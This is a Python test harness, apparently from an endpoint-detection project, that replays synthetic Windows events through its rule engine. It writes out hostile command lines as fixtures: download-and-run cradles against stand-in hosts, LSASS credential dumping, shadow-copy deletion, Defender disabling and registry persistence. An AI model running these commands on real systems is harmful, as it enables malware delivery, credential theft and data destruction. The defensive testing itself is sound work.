"""Check the rules the PCs get (tools/rules_all.py: rules/sheepdog.rules, and extra/extra.rules where
that is there): lint them, then replay events through the real agent (build\\sheepdog.exe test
--offline) and compare which rules fire. A line number is one of build/all/sheepdog.rules.

    python tools/rules_test.py            # from the repository root

Each case is one event and the exact set of rule ids it must raise. Cases with
an empty set are ordinary activity that must stay quiet. Add a case with every
rule you add or change.
"""
import importlib.util
import json
import pathlib
import re
import subprocess
import sys
import tempfile
from xml.sax.saxutils import escape

ROOT = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "tools"))
import rules_all  # noqa: E402

EXE = ROOT / "build" / "sheepdog.exe"

MAX_VALS, MAX_CONDS, MAX_RULES = 12, 8, 2048      # src/sheepdog.h
SIGMA = "sigma_"          # the id of a rule made from a Sigma rule (tools/sigma2sheepdog.py)
PATH_FIELDS = {"Image", "ParentImage", "TargetFilename", "ImageLoaded", "SourceImage", "TargetImage"}
LEVELS = {"low", "medium", "high", "critical"}

SYS = r"C:\Windows\System32"
PS = SYS + r"\WindowsPowerShell\v1.0\powershell.exe"
KPS = r"\Device\HarddiskVolume3\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"   # kernel sensor form
OFFICE = r"C:\Program Files\Microsoft Office\root\Office16"
BASH = r"\??\C:\Program Files\Git\usr\bin\bash.exe"          # as the kernel sensor gives it
GITBIN = r"C:\Program Files\Git\usr\bin"


def proc(image, cmd, parent=SYS + r"\explorer.exe"):
    return 1, {"Image": image, "CommandLine": cmd, "ParentImage": parent}


def access(source, target, mask):
    return 10, {"SourceImage": source, "TargetImage": target, "GrantedAccess": mask}


def reg(image, target, details):
    return 13, {"Image": image, "TargetObject": target, "Details": details}


def filec(image, name, event_id=11):
    return event_id, {"Image": image, "TargetFilename": name}


def driver(path):
    return 6, {"ImageLoaded": path}


CASES = [
    # ---------------- a command someone was talked into pasting (rules/sheepdog.rules)
    ("pasted: nslookup's answer run by cmd", proc(SYS + r"\cmd.exe", "cmd /c nslookup -q=txt a.x.example 192.0.2.1 | findstr Name | cmd"), {"cmd_runs_fetched_text"}),
    ("pasted: nslookup, each line called", proc(SYS + r"\cmd.exe", 'cmd /c for /f "tokens=2" %i in (\'nslookup a.x.example 192.0.2.1\') do call %i'), {"cmd_runs_fetched_text"}),
    ("pasted: a page run by cmd", proc(SYS + r"\cmd.exe", "cmd /c curl -sL https://x.example/a |cmd"), {"cmd_runs_fetched_text"}),
    ("cmd: a page read", proc(SYS + r"\cmd.exe", "cmd /c curl -s https://api.example/v1 | findstr version"), set()),
    ("cmd: a name looked up", proc(SYS + r"\cmd.exe", "cmd /c nslookup www.example"), set()),
    ("runtime: node in a folder of the user, from PowerShell", proc(r"C:\Users\a\AppData\Roaming\Node\node.exe", r"node.exe C:\Users\a\AppData\Roaming\Node\a.log", PS), {"runtime_in_user_folder"}),
    ("runtime: pythonw in Temp, from mshta", proc(r"\Device\HarddiskVolume3\Users\a\AppData\Local\Temp\p\pythonw.exe", "pythonw.exe a.py", SYS + r"\mshta.exe"), {"runtime_in_user_folder"}),
    ("runtime: Python as it installs itself", proc(r"C:\Users\a\AppData\Local\Programs\Python\Python313\python.exe", "python a.py", PS), set()),
    ("runtime: the Python of the Store", proc(r"C:\Users\a\AppData\Local\Microsoft\WindowsApps\python.exe", "python a.py", SYS + r"\cmd.exe"), set()),
    ("runtime: node by nvm", proc(r"C:\Users\a\AppData\Roaming\nvm\v22.1.0\node.exe", "node a.js", SYS + r"\cmd.exe"), set()),
    ("runtime: node of Program Files", proc(r"C:\Program Files\nodejs\node.exe", "node a.js", PS), set()),
    ("runtime: node that an app brought, started by the app", proc(r"C:\Users\a\AppData\Local\App\node.exe", "node a.js", r"C:\Users\a\AppData\Local\App\App.exe"), set()),
    ("console: no window", proc(SYS + r"\conhost.exe", "conhost.exe --headless cmd /c dir"), {"console_headless"}),
    ("console: of a terminal", proc(SYS + r"\conhost.exe", r"\??\C:\Windows\system32\conhost.exe --headless --width 120 --height 30 --signal 0x9c0 --server 0x9bc", r"C:\Users\a\AppData\Local\Programs\Microsoft VS Code\Code.exe"), set()),
    ("console: the ordinary one", proc(SYS + r"\conhost.exe", r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1", SYS + r"\cmd.exe"), set()),
    ("tool: pcalua starts PowerShell", proc(SYS + r"\pcalua.exe", "pcalua -a powershell -c dir"), {"tool_starts_shell"}),
    ("tool: forfiles clears old files", proc(SYS + r"\forfiles.exe", r'forfiles /p C:\logs /s /d -30 /c "cmd /c del @path"'), set()),
    ("dash: -enc with a longer one", proc(PS, "powershell \u2013enc SQBFAFgA"), {"ps_encoded"}),
    ("dash: each of the three, in a hidden window", proc(PS, "powershell \u2014w hidden \u2015enc SQBFAFgA"), {"ps_encoded_hidden"}),
    ("dash: one in the name of a file", proc(PS, "powershell -File \"C:\\docs\\a \u2013 b.ps1\""), set()),
    # ---------------- pictures of the screen
    ("screen: ffmpeg records it", proc(r"C:\Users\a\Downloads\ffmpeg.exe", "ffmpeg -f gdigrab -framerate 5 -i desktop out.mp4"), {"screen_capture_command"}),
    ("screen: ffmpeg, the newer way", proc(r"C:\tools\ffmpeg.exe", "ffmpeg -filter_complex ddagrab=0 -t 10 a.mp4"), {"screen_capture_command"}),
    ("screen: nircmd under another name", proc(r"C:\Users\a\AppData\Local\Temp\n.exe", r"n.exe savescreenshot C:\t\a.png"), {"screen_capture_command"}),
    ("screen: ffmpeg turns one film into another", proc(r"C:\tools\ffmpeg.exe", "ffmpeg -i in.mov out.mp4"), set()),
    ("screen: the word looked for in a file", proc(r"C:\tools\rg.exe", "rg ddagrab notes.md"), set()),
    ("screen: the steps recorder, by a command", proc(SYS + r"\psr.exe", r"psr.exe /start /output C:\t\a.zip /sc 1 /gui 0"), {"screen_steps_recorder"}),
    ("screen: the steps recorder, opened by hand", proc(SYS + r"\psr.exe", "psr.exe"), set()),
    # ---------------- PowerShell
    ("ps: hidden + encoded", proc(PS, "powershell.exe -nop -w hidden -enc SQBFAFgA"), {"ps_encoded_hidden"}),
    ("ps: hidden + encoded, kernel path", proc(KPS, "powershell -WindowStyle Hidden -EncodedCommand SQBFAFgA"),
     {"ps_encoded_hidden"}),
    ("ps: encoded only", proc(PS, "powershell.exe -NoProfile -enc SQBFAFgA"), {"ps_encoded"}),
    ("ps: -e short form", proc(PS, "powershell -e SQBFAFgA"), {"ps_encoded"}),
    ("ps: -Encoding is not -enc", proc(PS, 'powershell -Command "Get-Content a.txt | Out-File -Encoding utf8 b.txt"'), set()),
    ("ps: -ExecutionPolicy is not -e", proc(PS, "powershell -ExecutionPolicy Bypass -File C:\\tools\\setup.ps1"), set()),
    ("ps: download cradle", proc(PS, "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')\""),
     {"ps_download_exec"}),
    ("ps: pipe to iex", proc(PS, "powershell -c \"irm https://x.example/i.ps1 | iex\""), {"ps_download_exec"}),
    ("ps: plain web request", proc(PS, "powershell -c \"Invoke-WebRequest https://example.org -OutFile a.html\""), set()),
    ("ps: opens iexplore (not iex)", proc(PS, "powershell -c \"Start-Process iexplore http://intranet\""), set()),
    ("defender: realtime off", proc(PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true"), {"defender_disable"}),
    ("defender: exclusion", proc(PS, "powershell Add-MpPreference -ExclusionPath C:\\dev"), {"defender_exclusion"}),
    ("defender: status query", proc(PS, "powershell Get-MpPreference"), set()),

    # ---------------- documents, mail, browser
    ("office: word -> cmd", proc(SYS + r"\cmd.exe", "cmd.exe /c whoami > a.txt", OFFICE + r"\WINWORD.EXE"), {"office_child_shell"}),
    ("office: excel -> powershell", proc(PS, "powershell -c calc", OFFICE + r"\EXCEL.EXE"), {"office_child_shell"}),
    ("office: outlook -> photo viewer", proc(SYS + r"\rundll32.exe", "rundll32.exe shimgvw.dll,ImageView_Fullscreen C:\\a.jpg",
                                             OFFICE + r"\OUTLOOK.EXE"), set()),
    ("office: word -> print helper", proc(r"C:\Windows\splwow64.exe", "splwow64.exe 8192", OFFICE + r"\WINWORD.EXE"), set()),
    ("office: outlook -> a link", proc(SYS + r"\rundll32.exe", "rundll32.exe url.dll,FileProtocolHandler https://example.org/",
                                       OFFICE + r"\OUTLOOK.EXE"), set()),
    ("office: word -> a SharePoint link", proc(SYS + r"\rundll32.exe", r"rundll32.exe C:\WINDOWS\system32\davclnt.dll,DavSetCookie sp https://sp/x.docx",
                                               OFFICE + r"\WINWORD.EXE"), set()),
    ("office: outlook -> open with", proc(SYS + r"\rundll32.exe", r"rundll32.exe C:\WINDOWS\system32\shell32.dll,OpenAs_RunDLL C:\a.xyz",
                                          OFFICE + r"\OUTLOOK.EXE"), set()),
    ("office: excel -> rundll32 with a dll in Temp", proc(SYS + r"\rundll32.exe", r"rundll32.exe C:\Users\a\AppData\Local\Temp\x.dll,Start",
                                                          OFFICE + r"\EXCEL.EXE"), {"office_child_rundll32"}),
    ("office: word -> schtasks", proc(SYS + r"\schtasks.exe", r"schtasks /create /tn upd /tr C:\Users\Public\u.exe /sc onlogon",
                                      OFFICE + r"\WINWORD.EXE"), {"office_child_tool", "schtasks_script"}),
    ("office: excel -> wmic, kernel path", proc(r"\Device\HarddiskVolume3\Windows\System32\wbem\WMIC.exe", "wmic os get caption",
                                                r"\Device\HarddiskVolume3\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"),
     {"office_child_tool"}),
    ("office: onenote -> curl", proc(SYS + r"\curl.exe", "curl -o a.dat https://x.example/a", OFFICE + r"\ONENOTE.EXE"), {"office_child_tool"}),
    ("office: explorer -> schtasks", proc(SYS + r"\schtasks.exe", "schtasks /query"), set()),
    ("office: equation editor -> anything",
     proc(r"C:\Users\a\AppData\Roaming\svhost.exe", "svhost.exe",
          r"C:\Program Files\Common Files\microsoft shared\EQUATION\EQNEDT32.EXE"), {"eqnedt_child"}),
    ("office: word -> program in Temp", proc(r"C:\Users\a\AppData\Local\Temp\upd.exe", "upd.exe", OFFICE + r"\WINWORD.EXE"),
     {"office_child_from_temp"}),
    ("office: outlook -> installer in Downloads", proc(r"C:\Users\a\Downloads\setup.exe", "setup.exe", OFFICE + r"\OUTLOOK.EXE"),
     {"office_child_from_temp"}),
    ("office: excel -> program in Public", proc(r"C:\Users\Public\x.exe", "x.exe", OFFICE + r"\EXCEL.EXE"),
     {"office_child_from_temp", "exec_from_odd_folder"}),
    ("office: outlook -> Teams", proc(r"C:\Users\a\AppData\Local\Microsoft\Teams\current\Teams.exe", "Teams.exe", OFFICE + r"\OUTLOOK.EXE"), set()),
    ("office: word -> Acrobat", proc(r"C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe", "Acrobat.exe", OFFICE + r"\WINWORD.EXE"), set()),
    ("mail: attachment is a program",
     proc(r"C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\invoice.exe", "invoice.exe", OFFICE + r"\OUTLOOK.EXE"),
     {"mail_attachment_program"}),
    ("mail: attachment is a program, kernel path",
     proc(r"\Device\HarddiskVolume3\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\scan.scr", "scan.scr /S",
          r"\Device\HarddiskVolume3\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"), {"mail_attachment_program"}),
    ("mail: attachment is a script",
     proc(SYS + r"\wscript.exe", r'wscript.exe "C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\order.js"',
          OFFICE + r"\OUTLOOK.EXE"), {"mail_attachment_script", "office_child_shell"}),
    ("mail: attachment is a script, opened from another mail program",
     proc(SYS + r"\wscript.exe", r'wscript.exe "C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\order.js"'),
     {"mail_attachment_script"}),
    ("mail: attachment is a batch file",
     proc(SYS + r"\cmd.exe", r'cmd.exe /c ""C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\run.bat""',
          OFFICE + r"\OUTLOOK.EXE"), {"mail_attachment_script", "office_child_shell"}),
    ("mail: attachment is a pdf",
     proc(r"C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe",
          r'Acrobat.exe "C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\report.pdf"', OFFICE + r"\OUTLOOK.EXE"),
     set()),
    ("macro doc: from mail",
     proc(OFFICE + r"\WINWORD.EXE",
          r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\seikyu.docm" /o ""',
          OFFICE + r"\OUTLOOK.EXE"), {"macro_doc_from_outside"}),
    ("macro doc: from Downloads, kernel path",
     proc(r"\Device\HarddiskVolume3\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
          r'"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE" "C:\Users\a\Downloads\Kessan.XLSM"'), {"macro_doc_from_outside"}),
    ("macro doc: an ordinary document from mail",
     proc(OFFICE + r"\WINWORD.EXE",
          r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\annai.docx" /o ""',
          OFFICE + r"\OUTLOOK.EXE"), set()),
    ("macro doc: from the documents folder",
     proc(OFFICE + r"\EXCEL.EXE", r'"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE" "C:\Users\a\Documents\kaikei\shiwake.xlsm"'), set()),
    ("macro doc: from a share",
     proc(OFFICE + r"\EXCEL.EXE", r'"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE" "\\nas\kyoyu\kintai.xlsm"'), set()),
    ("pdf: reader -> cmd", proc(SYS + r"\cmd.exe", "cmd /c a.bat", r"C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe"),
     {"pdf_child_shell"}),
    ("browser: chrome -> wscript", proc(SYS + r"\wscript.exe", 'wscript.exe "C:\\Users\\a\\Downloads\\invoice.js"',
                                        r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
     {"browser_child_script", "script_from_download"}),
    ("browser: chrome -> cmd (native messaging)", proc(SYS + r"\cmd.exe", 'cmd.exe /d /c "C:\\Program Files\\App\\host.bat"',
                                                       r"C:\Program Files\Google\Chrome\Application\chrome.exe"), set()),
    ("script: from zip", proc(SYS + r"\wscript.exe", 'wscript.exe "C:\\Users\\a\\AppData\\Local\\Temp\\7zO4F2\\doc.vbs"'),
     {"script_from_download"}),
    ("script: wscript runs a script out of the web cache (started by the WMI service, not by word)",
     proc(SYS + r"\wscript.exe", 'wscript.exe "C:\\Users\\a\\AppData\\Local\\Microsoft\\Windows\\INetCache\\IE\\WT2H5AWS\\hrd.min[1].js"',
          SYS + r"\wbem\WmiPrvSE.exe"), {"script_from_web_cache"}),
    ("script: word starts mshta on a page it fetched",
     proc(SYS + r"\mshta.exe", 'mshta.exe "C:\\Users\\a\\AppData\\Local\\Microsoft\\Windows\\INetCache\\IE\\A1B2C3D4\\upd[1].hta"',
          OFFICE + r"\WINWORD.EXE"), {"script_from_web_cache", "office_child_shell"}),
    ("script: cmd lists the web cache's other folders",
     proc(SYS + r"\cmd.exe", 'cmd.exe /c dir "C:\\Users\\a\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Low"'), set()),
    ("script: logon script on a share", proc(SYS + r"\cscript.exe", "cscript.exe //nologo \\\\server\\netlogon\\map.vbs"), set()),
    ("double extension", proc(r"C:\Users\a\Desktop\invoice.pdf.exe", "invoice.pdf.exe"), {"double_extension_run"}),

    # ---------------- built-in tools
    ("mshta: remote", proc(SYS + r"\mshta.exe", "mshta.exe http://x.example/a.hta"), {"mshta_remote"}),
    ("mshta: local hta", proc(SYS + r"\mshta.exe", 'mshta.exe "C:\\Program Files\\App\\help.hta"'), set()),
    ("regsvr32: scriptlet", proc(SYS + r"\regsvr32.exe", "regsvr32 /s /n /u /i:http://x.example/a.sct scrobj.dll"),
     {"regsvr32_scriptlet"}),
    ("regsvr32: ordinary dll", proc(SYS + r"\regsvr32.exe", 'regsvr32 /s "C:\\Program Files\\App\\a.dll"'), set()),
    ("rundll32: javascript", proc(SYS + r"\rundll32.exe", 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";alert(1)'),
     {"rundll32_script"}),
    ("rundll32: control panel", proc(SYS + r"\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"), set()),
    ("certutil: download", proc(SYS + r"\certutil.exe", "certutil -urlcache -split -f http://x.example/a.exe a.exe"),
     {"certutil_download"}),
    ("certutil: decode", proc(SYS + r"\certutil.exe", "certutil -decode a.b64 a.exe"), {"certutil_decode"}),
    ("certutil: hash a file", proc(SYS + r"\certutil.exe", "certutil -hashfile a.zip SHA256"), set()),
    ("bitsadmin: transfer", proc(SYS + r"\bitsadmin.exe", "bitsadmin /transfer j http://x.example/a.exe C:\\a.exe"),
     {"bitsadmin_transfer"}),
    ("msiexec: remote", proc(SYS + r"\msiexec.exe", "msiexec /q /i https://x.example/a.msi"), {"msiexec_remote"}),
    ("msiexec: local", proc(SYS + r"\msiexec.exe", 'msiexec /i "C:\\Users\\a\\Downloads\\app.msi"'), set()),
    ("wmic: process create", proc(SYS + r"\wbem\WMIC.exe", 'wmic process call create "cmd /c a.bat"'), {"wmic_process_create"}),
    ("wmic: inventory", proc(SYS + r"\wbem\WMIC.exe", "wmic bios get serialnumber"), set()),
    ("schtasks: script task", proc(SYS + r"\schtasks.exe", 'schtasks /create /tn upd /tr "powershell -c a" /sc onlogon'),
     {"schtasks_script"}),
    ("schtasks: query", proc(SYS + r"\schtasks.exe", "schtasks /query /fo list"), set()),

    # ---------------- ransomware
    ("vssadmin: delete", proc(SYS + r"\vssadmin.exe", "vssadmin.exe Delete Shadows /All /Quiet"), {"shadow_delete_vssadmin"}),
    ("vssadmin: list", proc(SYS + r"\vssadmin.exe", "vssadmin list shadows"), set()),
    ("wmic: shadowcopy delete", proc(SYS + r"\wbem\WMIC.exe", "wmic shadowcopy delete"), {"shadow_delete_wmic"}),
    ("ps: shadowcopy delete", proc(PS, "powershell Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}"),
     {"shadow_delete_powershell"}),
    ("wbadmin: delete catalog", proc(SYS + r"\wbadmin.exe", "wbadmin delete catalog -quiet"), {"backup_delete_wbadmin"}),
    # the "test detection" button of the PC's own page (src/localui.c): this rule, and no other
    ("test detection from the page", proc(SYS + r"\cmd.exe", '"' + SYS + r'\cmd.exe" /d /c rem SHEEPDOG-TEST-DETECTION',
                                          r"C:\Program Files\sheepdog\sheepdogw.exe"), {"sheepdog_test_detection"}),
    ("cmd doing nothing", proc(SYS + r"\cmd.exe", '"' + SYS + r'\cmd.exe" /d /c rem hello',
                               r"C:\Program Files\sheepdog\sheepdogw.exe"), set()),
    ("bcdedit: recovery off", proc(SYS + r"\bcdedit.exe", "bcdedit /set {default} recoveryenabled No"), {"recovery_disable_bcdedit"}),
    ("bcdedit: enum", proc(SYS + r"\bcdedit.exe", "bcdedit /enum"), set()),
    ("file: ransomware rename", filec(r"C:\Users\a\AppData\Local\Temp\x.exe", r"C:\Users\a\Documents\plan.docx.lockbit", 15),
     {"ransom_extension_1"}),
    ("file: ransomware create, kernel path", filec("", r"\Device\HarddiskVolume3\Users\a\Documents\a.xlsx.rhysida"),
     {"ransom_extension_2"}),
    ("file: ransom note", filec(r"C:\x.exe", r"C:\Users\a\Desktop\HOW_TO_DECRYPT.txt"), {"ransom_note"}),
    ("file: ordinary readme", filec(r"C:\Program Files\App\setup.exe", r"C:\Program Files\App\app_readme.txt"), set()),
    ("file: ordinary document", filec(OFFICE + r"\WINWORD.EXE", r"C:\Users\a\Documents\plan.docx"), set()),

    # ---------------- credentials
    ("lsass: comsvcs minidump", proc(SYS + r"\rundll32.exe", "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\a.dmp full"),
     {"lsass_dump_comsvcs"}),
    ("lsass: procdump", proc(r"C:\tools\procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe a.dmp"), {"lsass_dump_procdump"}),
    ("lsass: procdump, started by a shell (its own start is what counts)",
     proc(r"C:\tools\procdump64.exe", "procdump64 -ma lsass.exe a.dmp", BASH), {"lsass_dump_procdump"}),
    ("lsass: procdump under another name", proc(r"C:\Users\a\AppData\Local\Temp\p.exe", "p.exe -accepteula -ma lsass.exe a.dmp"),
     {"lsass_dump_renamed"}),
    ("lsass: procdump under another name, with a slash", proc(r"C:\tools\p.exe", "p.exe /ma lsass a.dmp"), {"lsass_dump_renamed"}),
    ("lsass: procdump on another PC", proc(r"C:\tools\PsExec64.exe", r"PsExec64.exe \\PC2 -s procdump -ma lsass.exe C:\a.dmp"),
     {"lsass_dump_procdump"}),
    ("lsass: procdump on another PC, through PowerShell",
     proc(PS, "powershell Invoke-Command -ComputerName PC2 { C:\\t\\procdump.exe -ma lsass.exe C:\\a.dmp }"), {"lsass_dump_procdump"}),
    ("lsass: comsvcs from PowerShell", proc(PS, "powershell rundll32 C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\a.dmp full"),
     {"lsass_dump_comsvcs"}),
    # the words alone, in a program that only hands them on: writing a file, looking for them
    ("words only: a file written by a shell",
     proc(BASH, "bash.exe -c \"cat > pages.json <<'E'\n{\"lsass-memory\": \"lsass_dump_comsvcs lsass_dump_procdump\"}\nE\"", BASH), set()),
    ("words only: the text of a manual",
     proc(BASH, "bash.exe -c \"cat > a.txt <<'E'\nprocdump -ma lsass.exe / comsvcs.dll, MiniDump / win32_shadowcopy delete / wevtutil cl System / "
                "Set-MpPreference -DisableRealtimeMonitoring / Add-MpPreference -ExclusionPath\nE\""), {"sigma_5afee48e-67dd-4e03-a783-f74259dcf998"}),      # (a rule of Sigma: it only records)
    ("words only: grep", proc(GITBIN + r"\grep.exe", "grep -rn \"procdump.*lsass\" rules", BASH), set()),
    ("words only: git", proc(r"C:\Program Files\Git\cmd\git.exe", "git commit -m \"lsass: procdump and comsvcs minidump\"", BASH), set()),
    ("-ma of another program", proc(r"C:\tools\backup.exe", "backup.exe -ma D:\\data"), set()),
    ("reg: save SAM", proc(SYS + r"\reg.exe", "reg save HKLM\\SAM C:\\a.hiv"), {"reg_save_hives"}),
    ("reg: query", proc(SYS + r"\reg.exe", "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion"), set()),
    ("lsass: read by unknown program", access(r"C:\Users\a\AppData\Local\Temp\m.exe", SYS + r"\lsass.exe", "0x1010"),
     {"proc_lsass_access"}),
    ("lsass: read, source unknown to the agent", access("", SYS + r"\lsass.exe", "0x1fffff"), {"proc_lsass_access"}),
    ("lsass: Defender", access(r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1\MsMpEng.exe", SYS + r"\lsass.exe", "0x1fffff"),
     set()),
    ("lsass: system process", access(SYS + r"\svchost.exe", SYS + r"\lsass.exe", "0x1fffff"), set()),
    ("lsass: task manager", access(SYS + r"\Taskmgr.exe", SYS + r"\lsass.exe", "0x1410"), set()),
    ("lsass: limited query only", access(r"C:\Program Files\App\a.exe", SYS + r"\lsass.exe", "0x1000"), set()),
    ("access: other target", access(r"C:\Users\a\m.exe", SYS + r"\notepad.exe", "0x1fffff"), set()),
    ("remote thread into lsass", (8, {"SourceImage": r"C:\Users\a\m.exe", "TargetImage": SYS + r"\lsass.exe"}),
     {"remote_thread_lsass"}),
    ("remote thread from system", (8, {"SourceImage": SYS + r"\csrss.exe", "TargetImage": SYS + r"\lsass.exe"}), set()),
    # Windows' own kernel (process 4) starts threads in LSASS; the sensor has no file name for it
    ("remote thread from the kernel: no name", (8, {"SourceProcessId": "4", "TargetProcessId": "1656", "TargetImage": SYS + r"\lsass.exe"}), set()),
    ("remote thread from the kernel: named System", (8, {"SourceProcessId": "4", "SourceImage": "\\System", "TargetImage": SYS + r"\lsass.exe"}), set()),
    ("remote thread into lsass: a program without a name", (8, {"SourceProcessId": "5120", "TargetImage": SYS + r"\lsass.exe"}),
     {"remote_thread_lsass"}),

    # ---------------- persistence
    ("run key: by powershell, kernel form",
     reg(PS, r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "Updater"), {"reg_run_by_script"}),
    ("run key: by reg.exe, sysmon form",
     reg(SYS + r"\reg.exe", r"HKU\S-1-5-21\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater", "C:\\Users\\a\\u.exe"),
     {"reg_run_by_script"}),
    ("run key: by an installer", reg(r"C:\Users\a\AppData\Local\Microsoft\OneDrive\OneDriveSetup.exe",
                                     r"\REGISTRY\USER\S-1-5-21\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", "OneDrive"), set()),
    ("ifeo debugger: kernel form",
     reg(SYS + r"\reg.exe", r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe",
         "Debugger"), {"reg_ifeo_debugger"}),
    ("ifeo debugger: sysmon form",
     reg(SYS + r"\reg.exe", r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger",
         r"C:\Windows\System32\cmd.exe"), {"reg_ifeo_debugger_sysmon"}),
    ("ifeo: other value", reg(SYS + r"\svchost.exe",
                              r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\a.exe",
                              "MitigationOptions"), set()),
    ("winlogon: kernel form", reg(r"C:\x.exe", r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", "Userinit"),
     {"reg_winlogon"}),
    ("winlogon: sysmon form", reg(r"C:\x.exe", r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell", "explorer.exe, x.exe"),
     {"reg_winlogon_sysmon"}),
    ("winlogon: other value", reg(SYS + r"\winlogon.exe", r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
                                  "LastUsedUsername"), set()),
    ("appinit: kernel form", reg(r"C:\x.exe", r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows", "AppInit_DLLs"),
     {"reg_appinit"}),
    ("appinit: sysmon form", reg(r"C:\x.exe", r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs", "C:\\x.dll"),
     {"reg_appinit_sysmon"}),
    ("service: by powershell", reg(PS, r"\REGISTRY\MACHINE\SYSTEM\CurrentControlSet\Services\upd", "ImagePath"), {"reg_service_by_script"}),
    ("service: by the service manager", reg(SYS + r"\services.exe", r"\REGISTRY\MACHINE\SYSTEM\CurrentControlSet\Services\upd", "Start"),
     set()),
    ("startup: script dropped", filec(PS, r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\upd.vbs"),
     {"startup_folder_drop"}),
    ("startup: shortcut by an installer",
     filec(r"C:\Users\a\Downloads\setup.exe", r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\App.lnk"), set()),
    ("office: writes an exe", filec(OFFICE + r"\EXCEL.EXE", r"C:\Users\a\AppData\Local\Temp\a.exe"), {"office_drops_executable"}),
    ("office: onenote writes an hta", filec(OFFICE + r"\ONENOTE.EXE", r"C:\Users\a\AppData\Local\Temp\OneNote\16.0\Exported\a.hta"),
     {"office_drops_executable"}),
    ("office: the sign-in window of word caches a page's script",
     filec(OFFICE + r"\WINWORD.EXE", r"\Device\HarddiskVolume3\Users\a\AppData\Local\Microsoft\Windows\INetCache\IE\WT2H5AWS\hrd.min[1].js"), set()),
    ("office: word fetches an exe into the web cache",
     filec(OFFICE + r"\WINWORD.EXE", r"C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\IE\WT2H5AWS\upd[1].exe"), {"office_cache_executable"}),
    ("office: outlook opens an attached script",
     filec(OFFICE + r"\OUTLOOK.EXE", r"C:\Users\a\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\seikyu.js"), {"office_drops_executable"}),
    ("office: word saves a document", filec(OFFICE + r"\WINWORD.EXE", r"C:\Users\a\Documents\houkoku.docx"), set()),
    ("office startup: a template dropped by a script",
     filec(PS, r"C:\Users\a\AppData\Roaming\Microsoft\Word\STARTUP\upd.dotm"), {"office_startup_drop"}),
    ("office startup: xlstart, kernel path",
     filec(r"\Device\HarddiskVolume3\Users\a\AppData\Local\Temp\x.exe",
           r"\Device\HarddiskVolume3\Users\a\AppData\Roaming\Microsoft\Excel\XLSTART\book.xlsb"), {"office_startup_drop"}),
    ("office startup: excel saves its own add-in",
     filec(OFFICE + r"\EXCEL.EXE", r"C:\Users\a\AppData\Roaming\Microsoft\AddIns\kaikei.xlam"), set()),
    ("office startup: word's own lock file",
     filec(OFFICE + r"\WINWORD.EXE", r"C:\Users\a\AppData\Roaming\Microsoft\Word\STARTUP\~$zotero.dotm"), set()),
    ("office startup: an installer package", filec(SYS + r"\msiexec.exe", r"C:\Program Files\Microsoft Office\root\Office16\STARTUP\pdfmaker.dotm"),
     set()),
    ("office security: macros allowed by reg.exe, kernel form",
     reg(SYS + r"\reg.exe", r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Word\Security", "VBAWarnings"),
     {"office_security_by_script"}),
    ("office security: protected view off by powershell, kernel form",
     reg(KPS, r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Excel\Security\ProtectedView", "DisableInternetFilesInPV"),
